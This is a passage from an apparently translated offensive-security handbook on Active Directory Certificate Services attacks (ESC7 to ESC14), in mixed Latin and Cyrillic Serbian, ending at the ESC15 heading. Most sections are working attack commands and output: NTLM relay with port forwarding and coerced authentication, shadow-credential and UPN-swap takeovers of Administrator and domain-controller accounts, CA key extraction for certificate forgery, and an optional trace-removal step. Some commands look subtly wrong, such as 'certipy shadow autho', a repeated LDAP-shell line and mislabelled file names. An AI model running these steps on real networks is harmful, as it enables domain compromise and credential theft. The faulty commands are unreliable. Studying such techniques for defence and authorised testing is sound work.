Pošto ciljni predložak **ne definiše podrazumevanu vrednost za to proširenje**, CA NEĆE zameniti vrednost koju kontroliše napadač kada zahtev konačno bude izdat. Zato dobijeni sertifikat sadrži proširenje koje je odabrao napadač, a koje može da:

* Ispuni zahteve za aplikacione smernice / smernice za izdavanje drugih ranjivih predložaka (što dovodi do eskalacije privilegija).
* Unese dodatne EKU-ove ili smernice kojima sertifikat dobija neočekivano poverenje u sistemima trećih strana.

Ukratko, ovlašćenje *Manage Certificates* – koje se ranije smatralo „manje moćnom“ polovinom ESC7 – sada se može iskoristiti za potpunu eskalaciju privilegija ili dugotrajno održavanje pristupa, bez menjanja konfiguracije CA-a i bez potrebe za restriktivnijim ovlašćenjem *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Zloupotreba primitive pomoću alata Certify 2.0

1. **Pošaljite zahtev za sertifikat koji će ostati *na čekanju*.** To se može nametnuti predloškom koji zahteva odobrenje menadžera:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Dodajte prilagođeno proširenje zahtevu na čekanju** pomoću nove komande `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Ako predložak već ne definiše proširenje *Certificate Issuance Policies* , gornja vrednost će biti sačuvana nakon izdavanja.*

3. **Izdajte zahtev** (ako vaša uloga ima i ovlašćenje *Manage Certificates* za odobravanje) ili sačekajte da ga odobri operater. Kada bude izdat, preuzmite sertifikat:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Dobijeni sertifikat sada sadrži zlonamerni OID smernice za izdavanje i može se koristiti u narednim napadima (npr. ESC13, eskalacija domena itd.).

> NAPOMENA: Isti napad se može izvesti pomoću alata Certipy ≥ 4.7, komande `ca` i parametra `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>NTLM prosleđivanje ka HTTP krajnjim tačkama AD CS-a – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Objašnjenje

> [!TIP]
> U okruženjima u kojima je **instaliran AD CS**, ako postoji **ranjiva veb krajnja tačka za upis** i objavljen je najmanje jedan **predložak sertifikata** koji dozvoljava **upisivanje računara u domenu i klijentsku autentifikaciju** (kao što je podrazumevani predložak **`Machine`** ), moguće je da napadač kompromituje **bilo koji računar na kojem je aktivna usluga spoolera**!

AD CS podržava nekoliko **metoda upisa zasnovanih na HTTP-u** , dostupnih putem dodatnih serverskih uloga koje administratori mogu da instaliraju. Ovi interfejsi za upis sertifikata zasnovan na HTTP-u podložni su **NTLM relay napadima**. Napadač sa **kompromitovane mašine može da se predstavi kao bilo koji AD nalog koji se autentifikuje putem dolaznog NTLM-a**. Dok se predstavlja kao nalog žrtve, napadač može da pristupi ovim veb-interfejsima i **zatraži sertifikat za autentifikaciju klijenta pomoću predložaka sertifikata `User` ili `Machine`**.

- **Veb-interfejs za upis** (starija ASP aplikacija dostupna na adresi `http://<caserver>/certsrv/`), podrazumevano koristi samo HTTP, što ne pruža zaštitu od NTLM relay napada. Pored toga, u zaglavlju HTTP Authorization izričito dozvoljava samo NTLM autentifikaciju, zbog čega bezbednije metode autentifikacije, kao što je Kerberos, ne mogu da se koriste.
- **Certificate Enrollment Service** (CES), veb-usluga **Certificate Enrollment Policy** (CEP) i **Network Device Enrollment Service** (NDES) podrazumevano podržavaju pregovaračku autentifikaciju putem zaglavlja HTTP Authorization. Pregovaračka autentifikacija **podržava i** Kerberos i **NTLM**, što napadaču omogućava da tokom relay napada **spusti nivo autentifikacije na NTLM** . Iako su ove veb-usluge podrazumevano omogućene za HTTPS, sam HTTPS **ne štiti od NTLM relay napada**. Zaštita HTTPS usluga od NTLM relay napada moguća je samo kada se HTTPS kombinuje sa povezivanjem kanala. Nažalost, AD CS ne aktivira Extended Protection for Authentication u IIS-u, što je neophodno za povezivanje kanala.<sup>[[6]](#references)</sup>

Uobičajeni **problem** kod NTLM relay napada jeste **kratko trajanje NTLM sesija** i nemogućnost napadača da koristi usluge koje **zahtevaju NTLM potpisivanje**.

Ipak, ovo ograničenje može da se prevaziđe iskorišćavanjem NTLM relay napada za pribavljanje sertifikata za korisnika: važenje sertifikata određuje trajanje sesije, a sertifikat se može koristiti sa uslugama koje **zahtevaju NTLM potpisivanje**. Uputstva za korišćenje ukradenog sertifikata potražite ovde:


{{#ref}}
account-persistence.md
{{#endref}}

Još jedno ograničenje NTLM relay napada jeste to što **nalog žrtve mora da se autentifikuje na mašini koju kontroliše napadač**. Napadač može da sačeka ili da pokuša da **iznudi** ovu autentifikaciju:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Zloupotreba**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` izlistava **omogućene HTTP krajnje tačke AD CS-a**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Svojstvo `msPKI-Enrollment-Servers` koriste korporativni izdavači sertifikata (CA) za čuvanje krajnjih tačaka usluge Certificate Enrollment Service (CES). Ove krajnje tačke mogu se izdvojiti i izlistati pomoću alata **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Zloupotreba pomoću alata Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Zloupotreba pomoću alata [Certipy](https://github.com/ly4k/Certipy)

Certipy podrazumevano šalje zahtev za sertifikat na osnovu predloška `Machine` ili `User`, u zavisnosti od toga da li se ime naloga koji se prosleđuje završava znakom `$`. Drugi predložak može da se navede pomoću parametra `-template`.

Za iznuđivanje autentifikacije može se koristiti tehnika poput [PetitPotam](https://github.com/ly4k/PetitPotam). Kada su u pitanju kontroleri domena, neophodno je navesti `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Nema bezbednosnog proširenja – ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Objašnjenje

Вредност **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) за **`msPKI-Enrollment-Flag`**, позната као ESC9, изоставља SID проширење `szOID_NTDS_CA_SECURITY_EXT` из сертификата. Старији примери ESC9 ослањају се на понашање компатибилности KDC-а (`StrongCertificateBindingEnforcement=1`) или на засебан пут слабијег мапирања Schannel-а. Вредност `1` је **историјална поставка компатибилности**, а не тренутна подразумевана вредност: Microsoft наводи да је замена за KDC престала да буде подржана ажурирањем безбедности за Windows од 9. септембра 2025. Проверите стварно ажурирање и крајњу тачку за аутентификацију циљног система пре примене старијег упутства.<sup>[[7]](#references)</sup> Погледајте [Microsoft-ово упутство о увођењу](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Услови под којима поставка ове заставице постаје значајна обухватају:

- На старијем, компатибилном KDC-у, важећа политика везивања сертификата дозвољава мапирање; алтернативно, крајња тачка Schannel-а засебно омогућава UPN мапирање преко бита `0x4` у `CertificateMappingMethods`.
- Сертификат је означен заставицом `CT_FLAG_NO_SECURITY_EXTENSION` у оквиру поставке `msPKI-Enrollment-Flag`.
- У сертификату је наведен било који EKU за аутентификацију клијента.
- Доступне су дозволе `GenericWrite` над било којим налогом који треба компромитовати.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Сценарио злоупотребе

Претпоставимо да `John@corp.local` има дозволе `GenericWrite` над налогом `Jane@corp.local` и да му је циљ да компромитује налог `Administrator@corp.local`. Шаблон сертификата `ESC9`, за који `Jane@corp.local` има дозволу за упис, конфигурисан је са заставицом `CT_FLAG_NO_SECURITY_EXTENSION` у поставци `msPKI-Enrollment-Flag`.

Најпре се помоћу Shadow Credentials прибавља хеш налога `Jane`, захваљујући дозволи `GenericWrite` коју има `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Затим се `userPrincipalName` налога `Jane` мења у `Administrator`, намерно изостављајући део домена `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Ова измена не крши ограничења, јер `Administrator@corp.local` и даље остаје различит од вредности `userPrincipalName` налога `Administrator`.

Након тога, од `Jane` се тражи сертификат из рањивог шаблона сертификата `ESC9`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Примећује се да `userPrincipalName` у сертификату одговара налогу `Administrator`, без икаквог „SID-а објекта“.

Затим се `userPrincipalName` налога `Jane` враћа на првобитну вредност, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Покушај аутентификације помоћу издатог сертификата сада даје NT хеш налога `Administrator@corp.local`. Команда мора да садржи `-domain <domain>` зато што у сертификату није наведен домен:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Слаба мапирања сертификата — ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Објашњење

У оквиру ESC10 често се разматрају две засебне политике мапирања сертификата. Проверите поставку на крајњој тачки која заправо обрађује одговарајућу аутентификацију:

- Schannel `CertificateMappingMethods` у оквиру `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` контролише мапирање TLS сертификата клијента на серверу апликације. Бит за UPN је `0x4`; на ажурираним системима подразумевана вредност је `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` под `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` је историјски контролисао компатибилност повезивања Kerberos сертификата. Вредност `1` није поуздана подразумевана вредност у актуелним системима, а Microsoft је окончао подршку за ово заобилазно подешавање ажурирањем безбедности оперативног система Windows од 9. септембра 2025. Његово стање само по себи не описује Schannel-ово UPN мапирање.<sup>[[7]](#references)</sup>

**Случај 1**

Историјски, када је старији KDC прихватао `StrongCertificateBindingEnforcement=0`; проверите ниво ажурирања јер ово заобилазно подешавање више није подржано на актуелним закрпљеним системима.

**Случај 2**

Када је на крајњој тачки Schannel-а за клијентске сертификате омогућен UPN бит (`0x4`) у оквиру `CertificateMappingMethods`. Ово је засебно подешавање од KDC-овог спровођења снажног повезивања и и даље захтева сертификат за потврду идентитета клијента за који се може поднети захтев за издавање, као и ефективну контролу над атрибутом мапираног налога.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Злоупотреба — случај 1

У старијој инсталацији у којој KDC и даље прихвата `StrongCertificateBindingEnforcement=0`, контрола над атрибутом `userPrincipalName` налога може бити део путање слабог мапирања до другог налога. Засебно треба проверити да ли су испуњени услови за издавање сертификата, мапирање, циљни идентитет и успешну потврду идентитета; ACE `GenericWrite` или вредност регистра сами по себи не доказују преузимање налога.

На пример, нападач који има дозволе `GenericWrite` над налогом `Jane@corp.local` настоји да компромитује налог `Administrator@corp.local`. Поступак је сличан поступку ESC9 и омогућава коришћење било ког предлошка сертификата.

Прво се помоћу Shadow Credentials преузима хеш налога `Jane`, злоупотребом дозволе `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Затим се атрибут `userPrincipalName` налога `Jane` мења у `Administrator`, намерно изостављајући део `@corp.local` како би се избегло кршење ограничења.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Након тога се, у име налога `Jane`, подноси захтев за сертификат који омогућава потврду идентитета клијента, користећи подразумевани предложак `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Затим се атрибут `userPrincipalName` налога `Jane` враћа на првобитну вредност, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Потврда идентитета помоћу прибављеног сертификата вратиће NT хеш налога `Administrator@corp.local`. У команди је неопходно навести домен јер сертификат не садржи податке о домену.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Злоупотреба — случај 2

Када `CertificateMappingMethods` садржи заставицу бита `UPN` (`0x4`), налог A са дозволом `GenericWrite` може да компромитује било који налог B који нема својство `userPrincipalName`, укључујући машинске налоге и уграђени администраторски налог домена `Administrator`.

У овом случају циљ је компромитовање налога `DC$@corp.local`. Најпре се, злоупотребом дозволе `GenericWrite`, помоћу Shadow Credentials прибавља хеш налога `Jane`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Затим се атрибут `userPrincipalName` налога `Jane` поставља на `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

У име налога `Jane` подноси се захтев за сертификат за потврду идентитета клијента, користећи подразумевани предложак `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

По завршетку овог поступка атрибут `userPrincipalName` налога `Jane` враћа се на првобитну вредност.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

За потврду идентитета преко Schannel-а користи се Certipy-јева опција `-ldap-shell`, која показује да је потврда идентитета успела као `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

У LDAP љусци, командама као што је `set_rbcd` омогућавају се напади делегацијом ограниченом на ресурсе (RBCD), што потенцијално може довести до компромитовања контролера домена.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Ова рањивост се односи и на сваки кориснички налог који нема `userPrincipalName` или код ког се он не поклапа са `sAMAccountName`. Подразумевани налог `Administrator@corp.local` је посебно погодна мета због повишених LDAP привилегија и чињенице да подразумевано нема `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Прослеђивање NTLM-а на ICPR — ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Објашњење

Ако CA сервер није конфигурисан са `IF_ENFORCEENCRYPTICERTREQUEST`, могући су NTLM relay напади без потписивања преко RPC услуге. [Референца је овде](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Можете користити `certipy` да проверите да ли је `Enforce Encryption for Requests` онемогућен; certipy ће приказати рањивости `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Сценарио злоупотребе

Потребно је подесити relay сервер:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Напомена: За контролере домена морамо навести `-template` у DomainController.

Или користити [sploutchy-јеву грану impacket-а](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Приступ љуском CA серверу ADCS са YubiHSM-ом — ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Објашњење

Администратори могу да подесе Certificate Authority тако да чува кључ на спољном уређају, као што је „Yubico YubiHSM2“.

Ако је USB уређај повезан са CA сервером преко USB порта или преко USB сервера у случају да је CA сервер виртуелна машина, потребан је кључ за аутентификацију (понекад назван „лозинка“) да би Key Storage Provider генерисао и користио кључеве у YubiHSM-у.

Овај кључ/лозинка се чува у регистру у отвореном тексту под `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Референца је [овде](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Сценарио злоупотребе

Ако је приватни кључ CA-а ускладиштен на физичком USB уређају, могуће га је преузети када добијете приступ љусци.

Прво треба да прибавите сертификат CA-а (он је јаван), а затим:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

На крају употребите команду certutil `-sign` да бисте фалсификовали нови произвољни сертификат помоћу сертификата CA-а и његовог приватног кључа.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Злоупотреба везе групе OID — ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Објашњење

Атрибут `msPKI-Certificate-Policy` омогућава додавање смернице за издавање у шаблон сертификата. Објекти `msPKI-Enterprise-Oid`, који су задужени за издавање смерница, могу се пронаћи у Naming Context-у конфигурације (CN=OID,CN=Public Key Services,CN=Services) контејнера PKI OID. Смерница се може повезати са AD групом помоћу атрибута `msDS-OIDToGroupLink` овог објекта, што систему омогућава да овласти корисника који представи сертификат као да је члан те групе. [Референца је овде](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Drugim rečima, kada korisnik ima dozvolu da upiše sertifikat i kada je sertifikat povezan sa OID grupom, korisnik može da nasledi privilegije te grupe.

Koristite [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) da biste pronašli OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Scenario zloupotrebe

Da biste pronašli dozvolu korisnika, možete koristiti `certipy find` ili `Certify.exe find /showAllPermissions`.

Ako `John` ima dozvolu da upiše `VulnerableTemplate`, korisnik može da nasledi privilegije grupe `VulnerableGroup`.

Sve što treba da uradi jeste da navede predložak; dobiće sertifikat sa pravima OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Zloupotreba eksplicitnog mapiranja sertifikata — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Objašnjenje

Opis na https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping je izuzetno detaljan. U nastavku je citiran originalni tekst.<sup>[[14]](#references)</sup>

ESC14 se odnosi na ranjivosti koje nastaju usled „slabog eksplicitnog mapiranja sertifikata“, prvenstveno zbog zloupotrebe atributa `altSecurityIdentities` na nalozima korisnika ili računara u Active Directory-ju, odnosno njegove nesigurne konfiguracije. Ovaj atribut sa više vrednosti omogućava administratorima da ručno povežu X.509 sertifikate sa AD nalogom u svrhu autentifikacije. Kada se unesu, ova eksplicitna mapiranja mogu da nadjačaju podrazumevanu logiku mapiranja sertifikata, koja se obično oslanja na UPN-ove ili DNS nazive u SAN-u sertifikata, odnosno na SID ugrađen u bezbednosno proširenje `szOID_NTDS_CA_SECURITY_EXT`.

„Slabo“ mapiranje nastaje kada je vrednost niske koja se koristi u atributu `altSecurityIdentities` za identifikaciju sertifikata previše široka, lako pogodiva, zasnovana na nejedinstvenim poljima sertifikata ili koristi komponente sertifikata koje je lako lažirati. Ako napadač može da pribavi ili napravi sertifikat čiji se atributi podudaraju sa tako slabo definisanim eksplicitnim mapiranjem za privilegovani nalog, može da se autentifikuje tim sertifikatom kao taj nalog i da se za njega izdaje.

Primeri potencijalno slabih niskih za mapiranje atributa `altSecurityIdentities` uključuju:

- Mapiranje isključivo prema uobičajenom zajedničkom imenu subjekta (CN): npr. `X509:<S>CN=SomeUser`. Napadač bi mogao da pribavi sertifikat sa ovim CN-om iz manje bezbednog izvora.
- Korišćenje previše opštih razlikovnih imena izdavaoca (DN) ili DN-ova subjekta, bez dodatnih ograničenja kao što su određeni serijski broj ili identifikator ključa subjekta: npr. `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Korišćenje drugih predvidivih obrazaca ili nekriptografskih identifikatora koje bi napadač mogao da ispuni sertifikatom koji može legitimno da pribavi ili falsifikuje (ako je kompromitovao CA ili pronašao ranjivi predložak, kao u ESC1).

Atribut `altSecurityIdentities` podržava različite formate mapiranja, kao što su:

- `X509:<I>IssuerDN<S>SubjectDN` (mapira se prema punom DN-u izdavaoca i subjekta)
- `X509:<SKI>SubjectKeyIdentifier` (mapira se prema vrednosti proširenja Subject Key Identifier sertifikata)
- `X509:<SR>SerialNumberBackedByIssuerDN` (mapira se prema serijskom broju, podrazumevano uz DN izdavaoca) — ovo nije standardni format; obično se koristi `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (mapira se prema imenu RFC822, obično imejl adresi, iz SAN-a)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (mapira se prema hešu SHA1 sirovog javnog ključa sertifikata — uglavnom je bezbedno)

Bezbednost ovih mapiranja zavisi od identifikatora u mapiranju. Microsoft klasifikuje mapiranja zasnovana na adresama e-pošte ili imenima subjekata, uključujući `X509:<RFC822>`, kao **slaba**. U režimu pune primene, sertifikat bez snažnog mapiranja se odbacuje; bezbednosno ažuriranje za Windows iz septembra 2025. uklonilo je mogućnost povratka u režim kompatibilnosti. Zato samo slabo mapiranje trenutno nije pouzdan način za lažno predstavljanje. Pre procene scenarija sa slabim mapiranjem proverite stvarni nivo zakrpa kontrolera domena i njegovo ponašanje pri mapiranju sertifikata. Pristup za pisanje u atribut `altSecurityIdentities` predstavlja zaseban trag: napadač koji poseduje odgovarajući pouzdani sertifikat možda može da doda **snažno** eksplicitno mapiranje, u zavisnosti od efektivnih dozvola i provere sertifikata. Pogledajte [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) i [istraživanje ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Neuspehe pri autentifikaciji sertifikatom takođe treba dijagnostikovati: onemogućen ciljni nalog ili istekla lozinka mogu da spreče prijavljivanje čak i kada je sam sertifikat i dalje važeći.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Scenario zloupotrebe

ESC14 cilja **eksplicitna mapiranja sertifikata** u usluzi Active Directory (AD), tačnije atribut `altSecurityIdentities`. Ako je ovaj atribut postavljen (namerno ili usled pogrešne konfiguracije), napadači mogu da se lažno predstavljaju kao nalozi tako što predoče sertifikate koji odgovaraju mapiranju.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Scenario A: Napadač može da piše u `altSecurityIdentities`

 **Preduslov**: Napadač ima dozvole za pisanje u atribut `altSecurityIdentities` ciljnog naloga ili dozvolu da dodeli takvu mogućnost u vidu jedne od sledećih dozvola za AD objekat ciljnog naloga:  
- Pisanje svojstva `altSecurityIdentities`  
- Pisanje svojstva `Public-Information`  
- Pisanje svojstva (sva svojstva)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Vlasnik*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Scenario B: Cilj ima slabo mapiranje X509RFC822 (e-pošta)

- **Istorijski/условни предуслов**: Cilj ima slabo mapiranje X509RFC822 u atributu `altSecurityIdentities`, a napadač može da izmeni atribut `mail` korisnika kome se izdaje sertifikat, a odgovarajući predložak uključuje tu adresu e-pošte u sertifikat za autentifikaciju klijenta, bez konfliktnog SID povezivanja. Za autentifikaciju je potrebno i okruženje koje i dalje prihvata slabo mapiranje; režim pune primene odbacuje mapiranja sertifikata koja se oslanjaju samo na slabo mapiranje. Mogućnost pisanja u atribut `mail` sama po sebi predstavlja samo trag.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Scenario C: Cilj ima mapiranje X509IssuerSubject

- **Preduslov**: Cilj ima slabo eksplicitno mapiranje X509IssuerSubject u atributu `altSecurityIdentities`. Napadač može da podesi atribut `cn` ili `dNSHostName` na principalu žrtve tako da odgovara predmetu mapiranja X509IssuerSubject ciljnog naloga. Zatim napadač može da zatraži izdavanje sertifikata kao žrtva i da tim sertifikatom izvrši autentifikaciju kao ciljni nalog.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Scenario D: Cilj ima mapiranje X509SubjectOnly

- **Предуслов:** Циљ има слабо експлицитно мапирање X509SubjectOnly у атрибуту `altSecurityIdentities`. Нападач може да постави атрибут `cn` или `dNSHostName` на налог жртве тако да одговара предмету X509SubjectOnly мапирања циља. Затим нападач може да затражи издавање сертификата у име жртве и да га употреби за аутентификацију као циљ.
### <span class="translation-source-anchor" id="concrete-operations"></span>конкретне операције
#### <span class="translation-source-anchor" id="scenario-a"></span>Сценарио A

Затражите сертификат на основу шаблона сертификата `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Сачувајте и конвертујте сертификат

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Аутентификујте се (помоћу сертификата)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Уклоните трагове (опционално)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

За конкретније методе напада у различитим сценаријима погледајте: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu смернице апликације (CVE-2024-49019) – ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Објашњење

